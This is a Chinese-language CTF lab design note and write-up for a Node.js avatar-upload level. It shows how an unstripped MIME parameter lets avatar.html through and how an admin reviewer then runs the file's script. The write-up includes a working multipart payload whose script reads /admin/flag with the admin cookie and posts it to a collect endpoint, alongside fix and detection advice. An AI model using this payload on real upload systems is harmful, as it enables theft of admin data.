# WriteUp · 第 10 关 Lantern Cloud 头像上传

> 本文件是设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与后端服务控制台） |
| 关卡 | 10 头像上传 |
| 栈 | Node.js 22 / 原生 `http`、`vm` |
| 镜像 | `upload-labs-next/lantern-10:1` |
| 端口 | 容器 8080，宿主 127.0.0.1:8110 |
| flag | `/flag`，`LAB_FLAG` 写入，444 |
| 目录 | `systems/lantern-cloud/levels/10-avatar-upload/` |
| 界面证据 | `docs/evidence/parse-dashboard.md` |

## 2. 环境与启动

```bash
cd systems/lantern-cloud/levels/10-avatar-upload
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8110/healthz   # ok
```

基座 `node:22-alpine`，共用 Lantern 外壳。容器只绑定 127.0.0.1，256 MB / 0.5 CPU，`no-new-privileges`。

## 3. 业务链路

1. `/`：成员列表。显示姓名、用户 ID、角色、团队、头像状态。
2. `/profile/u-1001`：成员资料。头像、上传表单、声明类型、审核状态、审核记录。
3. `POST /api/avatar`：接收 `uid` 与 `avatar`，保存头像，302 回资料页。
4. `POST /admin/review/u-1001`：审核员打开头像文件，执行其中的脚本，结果写入审核记录。
5. `/avatars/<文件名>`：按文件扩展名返回 Content-Type。

## 4. 相关源码

### 4.1 扩展名推导（`src/server.js`）

```js
const KNOWN = { 'image/jpeg': '.jpg', 'image/png': '.png', 'image/gif': '.gif', 'image/webp': '.webp' };
const BLOCKED = new Set(['.php', '.phtml', '.jsp', '.asp', '.aspx', '.exe', '.sh', '.cgi']);
...
const declared = String(file.type || '').toLowerCase();
let ext = KNOWN[declared];
if (!ext) ext = path.extname(file.filename).toLowerCase();
if (BLOCKED.has(ext)) { redirect(...); return; }
```

`KNOWN` 用精确字符串匹配。`image/jpeg;charset=utf-8` 带参数，匹配失败，代码回退到用户文件名 `avatar.html`；黑名单只挡脚本后缀，不挡 `.html`。

### 4.2 Content-Type 与审核（`reviewAvatar`）

```js
mime: ext === '.html' || ext === '.htm' ? 'text/html; charset=utf-8' : ...
...
const target = `${base}avatars/${encodeURIComponent(av.file)}`;
const fetched = await fetchRaw(target, { Cookie: ADMIN_COOKIE });
...
for (const s of scripts) vm.runInContext(s, ctx, { timeout: 1000 });
```

头像文件按 `.html` 返回 `text/html`；审核器以管理员 cookie 取回头像，执行其中的 `<script>`。脚本里的 `fetch` 带管理员 cookie，可读 `/admin/flag` 并写入 `/collect`。

## 5. 根因

一句话：**MIME 类型没有剥离参数，精确匹配失败后扩展名回退到用户文件名；头像目录按扩展名返回 `text/html`，管理员审核器又在同源执行头像内容。**

四个条件：

1. `Content-Type` 参数未规范化（`image/jpeg;charset=utf-8`）。
2. 精确匹配失败后不是拒绝，而是回退到原文件名扩展名。
3. 黑名单只挡脚本后缀，不挡 HTML。
4. 管理员审核器带着管理员 cookie 打开头像文件并执行脚本。

## 6. 复现步骤

### 6.1 正常头像

```bash
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9Zl1sAAAAASUVORK5CYII=' | base64 -d > avatar.png
curl -i -F uid=u-1001 -F "avatar=@avatar.png;type=image/png;filename=avatar.png" \
  http://127.0.0.1:8110/api/avatar
# 302 /profile/u-1001?uploaded=1
```

资料页显示 `u-u-1001-1.png`、`待审核`；提交审核后显示 `已审核`。

### 6.2 负对照

```bash
printf '<?php echo 1; ?>\n' > avatar.php
curl -i -F uid=u-1001 -F "avatar=@avatar.php;type=application/octet-stream;filename=avatar.php" \
  http://127.0.0.1:8110/api/avatar
# 302 /profile/u-1001?error=type
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8110/admin/flag
# 403
```

### 6.3 预期链

用 Python 构造带参数的分段头：

```python
b = '----lantern10'
html = "<html><script>fetch('/admin/flag').then(r=>r.text()).then(t=>fetch('/collect?uid=u-1001&data='+encodeURIComponent(t)))</script></html>"
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="uid"\r\n\r\nu-1001\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="avatar"; filename="avatar.html"\r\n'
    f'Content-Type: image/jpeg;charset=utf-8\r\n\r\n{html}\r\n'
    f'--{b}--\r\n'
).encode()
open('req.bin','wb').write(body)
```

```bash
curl -i -H 'Content-Type: multipart/form-data; boundary=----lantern10' \
  --data-binary @req.bin http://127.0.0.1:8110/api/avatar
# 302 /profile/u-1001?uploaded=1
curl -i -X POST http://127.0.0.1:8110/admin/review/u-1001
curl -sS http://127.0.0.1:8110/profile/u-1001
# 审核记录：flag{...}
```

### 6.4 失败分支

- `.php` + `application/octet-stream`：`error=type`，不保存。
- 正常 PNG：审核记录为空，不含 flag。
- 不触发审核：资料页只有 `待审核`。
- 直接打开 `/avatars/u-u-1001-2.html`：脚本会执行，但玩家没有管理员 cookie，`/admin/flag` 返回 403。

## 7. flag 获取与验证

```
[4] 预期链：MIME 参数 → 扩展名回退 → 审核预览执行
  ok   带 MIME 参数的头像被接受
  ok   资料页保留 .html 扩展名
  ok   资料页显示声明类型
  ok   恶意头像进入审核
  ok   审核预览执行头像脚本并回传目标内容
  ok   恶意头像同样走完审核
  ok   玩家仍无法直接读取目标内容
```

### 验证与结果

`checks/solve.sh` 覆盖 21 项断言：

| 段 | 覆盖 |
|---|---|
| [1] 正常业务 | PNG 上传、文件名、待审核、文件访问、审核完成 |
| [2] 反例 | `.php` 拒绝、不覆盖资料、无凭据 `/admin/flag` 403 |
| [3] 无剧透 | 3 个页面/资源关键词扫描 |
| [4] 预期链 | 带参数 MIME 接受、`.html` 保留、审核执行、flag 回传、玩家仍 403 |
| [5] 重置 | down -v 后头像归零、正常上传仍成立 |

复跑：

```bash
LAB_PORT=18110 bash systems/lantern-cloud/levels/10-avatar-upload/checks/solve.sh
```

## 8. 修复建议

1. **规范化 MIME**：用 `mime.ParseMediaType`/等价解析剥离参数，按 base type 比对；不要用原始字符串精确匹配。
2. **失败即拒绝**：MIME 未识别或与扩展名不一致时拒绝，不要回退到用户文件名。
3. **服务端决定扩展名**：头像保存为 `hash + '.png'` 等固定后缀，不使用用户文件名。
4. **上传目录禁止主动内容**：响应 `Content-Disposition: attachment`、`X-Content-Type-Options: nosniff`，或用独立静态域；不要按用户扩展名返回 `text/html`。
5. **审核器隔离**：审核头像不要用管理员 cookie 打开用户文件；使用独立域/一次性凭据，并禁止脚本执行。
6. **审计**：记录 MIME 原始值、规范化值、最终扩展名和审核器访问的文件。

## 9. 与真实来源的差异声明

- 机制来源：Parse Server CVE-2026-32728 的第二半——`Content-Type: image/jpeg;charset=utf-8` 参数未剥离，导致扩展名/类型校验失效（CVE JSON 在 `docs/reference/cve/CVE-2026-32728.json`）。
- 本关是自建 Node 应用，不是 Parse Server 源码复现；没有安装 Parse Server，也不声称复现其默认配置或补丁绕过。
- 审核器是 `vm` + `fetch` 的受限环境，用于在无浏览器容器中验证「管理员打开头像执行脚本」的效果；不是完整浏览器。
- 界面按 Parse Dashboard 源码布局与色值自建（`docs/evidence/parse-dashboard.md`），不使用 Parse 商标或素材。
- CVE 的受影响版本、CVSS、在野利用只作背景，不写进题面。

## 10. 检测与防御视角

- 上传请求中 `Content-Type` 带参数（`;charset=`）且文件名扩展名与声明类型不一致时告警。
- 头像/媒体目录出现 `.html`、`.htm`、`.svg` 等主动内容扩展名。
- 审核器访问用户文件后紧接访问内部敏感端点，或向外部收集端点发起请求。
- 对上传目录统一 `Content-Disposition: attachment` 与 `nosniff`；审核器使用无 cookie 的隔离浏览器。
